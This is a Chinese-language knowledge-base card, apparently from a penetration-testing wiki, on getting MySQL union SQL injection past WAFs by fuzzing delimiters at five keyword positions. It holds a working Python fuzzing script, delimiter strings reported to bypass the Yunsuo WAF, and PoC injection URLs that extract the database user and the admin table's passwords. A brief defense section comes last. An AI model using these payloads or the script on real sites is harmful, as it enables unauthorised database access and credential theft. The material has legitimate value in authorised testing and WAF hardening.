---
id: web-generic-sqli-five-position-delimiter-fuzz-waf-bypass
title: MySQL 注入关键字五位置分隔符 FUZZ：用两字符组合逐位测试空白、注释与标点，按回显筛出 WAF 绕过串
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-sqli-five-position-delimiter-fuzz-waf-bypass
tags:
- sqli
- mysql
- waf-bypass
- fuzz
- delimiter
- yunsuo
- cloudflare
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V972
  verified_at: '2026-11-20T16:28:40+08:00'
  notes: 已逐张核对原文 6 张图（五位置示意、Python 脚本与 root@localhost 命中、Intruder 200 结果、云锁 --" 绕过页、Cloudflare 仅对照请求）。修正 step 4：截图命中串为 --'/--"（%2D%2D%27/%2D%2D%22）、--+'/--+"（%2D%2D%2B%27/%2D%2D%2B%22）、--\N/--+\N，原卡 --"" 为误读；Cloudflare 部分保持未验证。与既有 web-generic-sqli-mysql-union-syntax-mutation-bypass 的差异成立：后者是具体变形写法合集，本卡是五位置两字符组合 FUZZ 方法论（脚本+200 筛选+云锁实测命中串），非重复。
url: /docs/web/generic/sqli/web-generic-sqli-five-position-delimiter-fuzz-waf-bypass/
draft: false
kb_aliases:
- SQL 关键字五个位
- 分隔符 fuzz 绕 WAF
- 云锁绕过
- 两字符组合 fuzz
- union select 之间插字符
- itertools.product 注入 fuzz
---

## 一句话结论

把 SQL 关键字之间的空隙拆成五个"位"（`uid=1` 与 union 之间、union 与 select 之间、select 与列之间、列与 from 之间、from 与表名之间），对每个位用空白符、注释、科学计数法、成对引号、`x@`、`{x key}`、内置函数等两字符组合做 FUZZ，以响应中出现正常查询结果（如 `root@localhost`）或状态码判断，即可为具体 WAF 找出仍被其放行的等价分隔符，用于 union 注入绕过。

## 原理

- WAF 规则通常按"关键字 + 空白/符号"的字面模式匹配；MySQL 词法允许关键字之间用多种等价分隔：空白类（`%09 %0a %0b %0c %0d %20 %a0`）、注释类（`/**/ %23 --+ /*!50000union*/`）、科学计数法（`1.`、`2e0`、`1.1`）、成对单双引号、`-@`/`%26@`/`-@@new`、`{x -2}` 花括号表达式、以及 `MD5('a')`、`reverse('xx')`、`ST_X(Point(1,2))` 等函数——替换后 SQL 语义仍合法，而 WAF 的正则不再命中。
- 不同 WAF 的规则宽严不同，可用的分隔串必须针对目标实测；把单个位可选的分隔符做两两组合（`itertools.product(List, repeat=2)`）穷举，逐个发出带该分隔的 union 查询，用响应差异筛出命中项，即可在有限请求内覆盖大量 WAF 规则盲区。
- 请求频率需要控制：短时间大量畸形请求会触发 WAF 的 IP 封禁，命中结果也会被误判。

## 触发条件

- 存在可用的 union 注入点（列数已知或可探测），但 `union select` 等关键字被 WAF 拦截；
- 响应可区分成功与拦截（正常回显、页面长度、状态码 200 等）；
- 允许一定量的探测请求且目标不会立即封禁来源。

## 利用步骤

1. 先确认注入点与列数，构造基准 payload：`-1' union select 1,user(),3 from users %23`；
2. 在关键字的五个位分别插入候选分隔符，用脚本或 Burp Intruder 批量请求；脚本按两个字符组合穷举并检查响应是否包含 `root@localhost`，命中写入结果文件：

```
import requests, itertools
List = ['%20','%09','%0a','%0b','%0c','%0d','%2d%2d','%23','%a0','%2D%2D%2B','%5C%4E','\\N']
num = 2
target = "http://target/Less-1/?id=-1' "
for i in itertools.product(List, repeat=num):
    s = ''.join(i)
    payload = "{}union select 1,user(),3 from users %23".format(s)
    r = requests.get(target + payload)
    if "root@localhost" in r.text:
        print(s)
```

3. 把 Burp 侧过滤设置隐藏 3xx/4xx/5xx，只留 200 响应并放慢请求速率（过快会被 ban IP）；状态 200 或回显正常的字符串即为该 WAF 放行的分隔符；
4. 在云锁场景中，Burp Intruder 命中（状态 200）的两字符组合包括 `--'`/`--"`（`%2D%2D%27`/`%2D%2D%22`）、`--+'`/`--+"`（`%2D%2D%2B%27`/`%2D%2D%2B%22`）、`--\N`/`--+\N`（`%2D%2D%5C%4E`/`%2D%2D%2B%5C%4E`），替换后可正常执行 union 查询；文中另以 `union DISTINCTROW select` 对 Cloudflare 站点做过对照请求，但未给出明确绕过结论，按未验证处理；
5. 将命中的分隔符代入实际注入语句继续取数据。

## PoC

基准与变形示例：

```
?id=-1' --+\Nunion select 1,user(),3 from users %23
?id=-1' --""union select 1,user from admin %23
?id=1 union DISTINCTROW select 1,pass,3 from admin %23
```

FUZZ 脚本见利用步骤第 2 步；候选列表可按目标 WAF 扩充（加入 `%27%27`、`%22%22`、`%28%29`、`%2E%65` 等）。

## 变体与关联

- MySQL union 语法变形合集（版本注释、注释换行、distinct/all/join/\N/{}/反引号等具体写法）：见 web-generic-sqli-mysql-union-syntax-mutation-bypass；
- sqlmap 多 tamper 自动组合绕过：见 web-generic-sqli-sqlmap-tamper-chain-waf-bypass；
- 版本注释 + 换行充当空白的自定义 tamper：见 web-generic-sqli-versioned-comment-newline-tamper-waf-bypass；
- 安全狗等特定 WAF 的空白/注释差异绕过见同目录 safedog 系列卡。

## 检测与防御

- WAF 侧对输入做规范化后再匹配：解码多重 URL 编码、去除注释、折叠空白与等价写法，避免只匹配字面 `union select`；
- 对高频畸形请求与同一来源的批量 200 探测做频率限制和封禁；
- 应用侧使用参数化查询，从根源消除注入；数据库账号最小权限并关闭详细报错。
